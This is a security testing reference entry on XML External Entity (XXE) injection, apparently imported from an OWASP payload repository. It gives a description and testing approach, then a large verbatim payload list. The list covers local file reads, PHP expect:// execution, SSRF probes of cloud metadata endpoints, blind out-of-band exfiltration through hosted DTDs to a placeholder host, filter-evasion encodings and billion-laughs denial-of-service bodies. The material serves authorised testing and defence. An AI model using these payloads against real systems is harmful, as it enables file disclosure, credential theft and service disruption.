<!-- status: done -->
## WEB-HUNT-14 · XML External Entity (XXE) Injection {#web-hunt-14}

> **Source — OWASP-Hunting v1.0.2** · repo category `XXE` · group *Injection*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-INJ-07 · XXE](#web-inj-07)

> ⚠ **Lab / authorised use only — payloads here can modify data, execute code, or disrupt service.** Use non-destructive proofs; never run in production.

### In plain English [SRB]
An XML parser that resolves external entities can be pointed at local files or internal URLs, so you read `/etc/passwd` or pivot to SSRF.

### Description
XXE occurs when an XML parser resolves attacker-controlled DTDs, entities or external resources. Impact ranges from local file disclosure and SSRF to denial of service and, in some parser/language combinations, code execution. XXE is distinct from general XML injection (see `XML-Injection/`) because the bug lives in parser configuration, not in how a document is built.

### Common Attack Vectors
- XML request bodies (SOAP, XML-RPC, REST endpoints that accept `application/xml` or `text/xml`)
- Content-type switching: JSON endpoints that also parse XML when the header is changed
- File formats that are XML inside a ZIP: DOCX, XLSX, PPTX, ODT, EPUB
- SVG, RSS/Atom, SAML, SOAP, XMP metadata and sitemap uploads or imports
- XInclude and XSLT features when the application cannot control the whole document
- Parameter entities for blind, out-of-band and error-based exfiltration

### Testing Approach
Start with a benign internal entity (`<!ENTITY t "xxe-marker">`) and confirm that the response reflects it. If entities expand, move to an out-of-band callback on infrastructure you control before attempting any file read. For blind cases use a hosted DTD and parameter entities. Read only harmless, well-known files (`/etc/hostname`, `win.ini`) and stop once resolution is proven. Test the same body with a changed `Content-Type`, and unpack Office/SVG fixtures to edit the XML parts. Parsers differ: Java, PHP (libxml), .NET, Python (lxml) and Ruby (Nokogiri) have different defaults, so record the parser if known.

### References
- [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [OWASP Web Security Testing Guide: XML Injection](https://owasp.org/www-project-web-security-testing-guide/)
- [PortSwigger Web Security Academy: XXE](https://portswigger.net/web-security/xxe)

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>xxe-payloads.txt</code> — 94 lines [OWASP-Hunting]</summary>

~~~~text
# XXE Payloads
# Each block is an independent request body. Replace oast.example.test and app.example.test with hosts you control.

# Entity expansion detection (no external resource, safe first probe)
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY t "xxe-marker">]><r>&t;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "xxe"><!ENTITY b "&a;-&a;">]><r>&b;</r>

# Classic local file read (Linux)
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/os-release">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///proc/self/cmdline">]><r>&x;</r>

# Classic local file read (Windows)
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///C:/Windows/win.ini">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///C:/Windows/System32/drivers/etc/hosts">]><r>&x;</r>

# Directory listing (Java parsers)
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///var/www/">]><r>&x;</r>

# Wrapper-based read of files with XML-breaking characters (PHP)
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/etc/hostname">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "expect://id">]><r>&x;</r>

# Java-specific protocol handlers
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "jar:http://oast.example.test/test.zip!/file.txt">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "netdoc:///etc/hostname">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "gopher://oast.example.test:80/_xxe-marker">]><r>&x;</r>

# XXE to SSRF (internal service and metadata probes)
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://oast.example.test/xxe-ssrf">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://127.0.0.1:80/">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://metadata.google.internal/computeMetadata/v1/">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://localhost:8080/actuator/env">]><r>&x;</r>

# Blind XXE: out-of-band interaction with a general entity
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://oast.example.test/blind-general">]><r>&x;</r>

# Blind XXE: out-of-band interaction with a parameter entity (use when general entities are blocked)
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://oast.example.test/blind-param"> %p;]><r>x</r>

# Blind XXE: external DTD exfiltration (body sent to the target)
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % d SYSTEM "http://oast.example.test/ext.dtd"> %d;]><r>&exfil;</r>

# Blind XXE: hosted ext.dtd content (file on your server)
<!ENTITY % f SYSTEM "file:///etc/hostname"><!ENTITY % w "<!ENTITY exfil SYSTEM 'http://oast.example.test/?d=%f;'>">%w;

# Blind XXE: hosted ext.dtd, FTP variant for multi-line files
<!ENTITY % f SYSTEM "file:///etc/os-release"><!ENTITY % w "<!ENTITY exfil SYSTEM 'ftp://oast.example.test/%f;'>">%w;

# Error-based XXE: hosted ext.dtd leaks file content in a parser error message
<!ENTITY % f SYSTEM "file:///etc/hostname"><!ENTITY % e "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%f;'>">%e;%err;

# Error-based XXE: reuse a local DTD already on the server (no outbound traffic needed)
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % local SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd"><!ENTITY % ISOamso '<!ENTITY &#x25; f SYSTEM "file:///etc/hostname"><!ENTITY &#x25; e "<!ENTITY &#x26;#x25; err SYSTEM &#x27;file:///nonexistent/&#x25;f;&#x27;>">&#x25;e;&#x25;err;'>%local;]><r>x</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % local SYSTEM "file:///opt/IBM/WebSphere/AppServer/properties/sip-app_1_0.dtd"><!ENTITY % condition 'aaa)><!ENTITY &#x25; f SYSTEM "file:///etc/hostname"><!ENTITY &#x25; e "<!ENTITY &#x26;#x25; err SYSTEM &#x27;file:///nonexistent/&#x25;f;&#x27;>">&#x25;e;&#x25;err;<!ELEMENT aa (bb'>%local;]><r>x</r>

# XInclude (use when you control only a value inside a server-built document)
<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/hostname"/>
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hostname"/></foo>
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://oast.example.test/xinclude"/></foo>

# SOAP envelope carrying a DOCTYPE
<?xml version="1.0"?><!DOCTYPE s [<!ENTITY x SYSTEM "file:///etc/hostname">]><soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Body><q>&x;</q></soapenv:Body></soapenv:Envelope>

# SVG upload / render
<?xml version="1.0" standalone="yes"?><!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/hostname">]><svg xmlns="http://www.w3.org/2000/svg" width="400" height="40"><text x="0" y="20">&x;</text></svg>
<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="http://oast.example.test/svg-image" width="1" height="1"/></svg>

# XLSX / DOCX / PPTX: add the DOCTYPE to [Content_Types].xml, xl/workbook.xml or word/document.xml inside the ZIP, then re-zip and upload
<?xml version="1.0" encoding="UTF-8" standalone="yes"?><!DOCTYPE x [<!ENTITY % d SYSTEM "http://oast.example.test/office.dtd"> %d;]>

# Encoding tricks to evade naive WAF/keyword filters (re-encode the whole document)
# UTF-16 BE body: iconv -f UTF-8 -t UTF-16BE payload.xml > payload16.xml  (send with Content-Type: application/xml; charset=utf-16)
# UTF-7 body: iconv -f UTF-8 -t UTF-7 payload.xml > payload7.xml
<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>
<?xml version="1.0" encoding="UTF-7"?>+ADw-!DOCTYPE r +AFs-+ADw-!ENTITY x SYSTEM +ACI-file:///etc/hostname+ACI-+AD4-+AF0-+AD4-+ADw-r+AD4-+ACY-x+ADs-+ADw-/r+AD4-

# Content-type switching: send the XML above to an endpoint that normally takes JSON
# Content-Type: application/xml
# Content-Type: text/xml
# Content-Type: application/x-www-form-urlencoded  (body: xml=<url-encoded document>)

# Entity expansion resource tests (billion laughs, quadratic blowup): run only against fixtures you own and cap with a timeout
<?xml version="1.0"?><!DOCTYPE l [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">]><l>&d;</l>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///dev/random">]><r>&x;</r>

# XSLT-assisted read where the parser also transforms stylesheets
<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><xsl:value-of select="document('file:///etc/hostname')"/></xsl:template></xsl:stylesheet>

# Detection of parser features without a DOCTYPE (schema location fetch)
<r xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:noNamespaceSchemaLocation="http://oast.example.test/schema.xsd">x</r>
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `XXE` (README + xxe-payloads.txt), MIT-licensed. Cross-ref: WEB-INJ-07 · XXE.
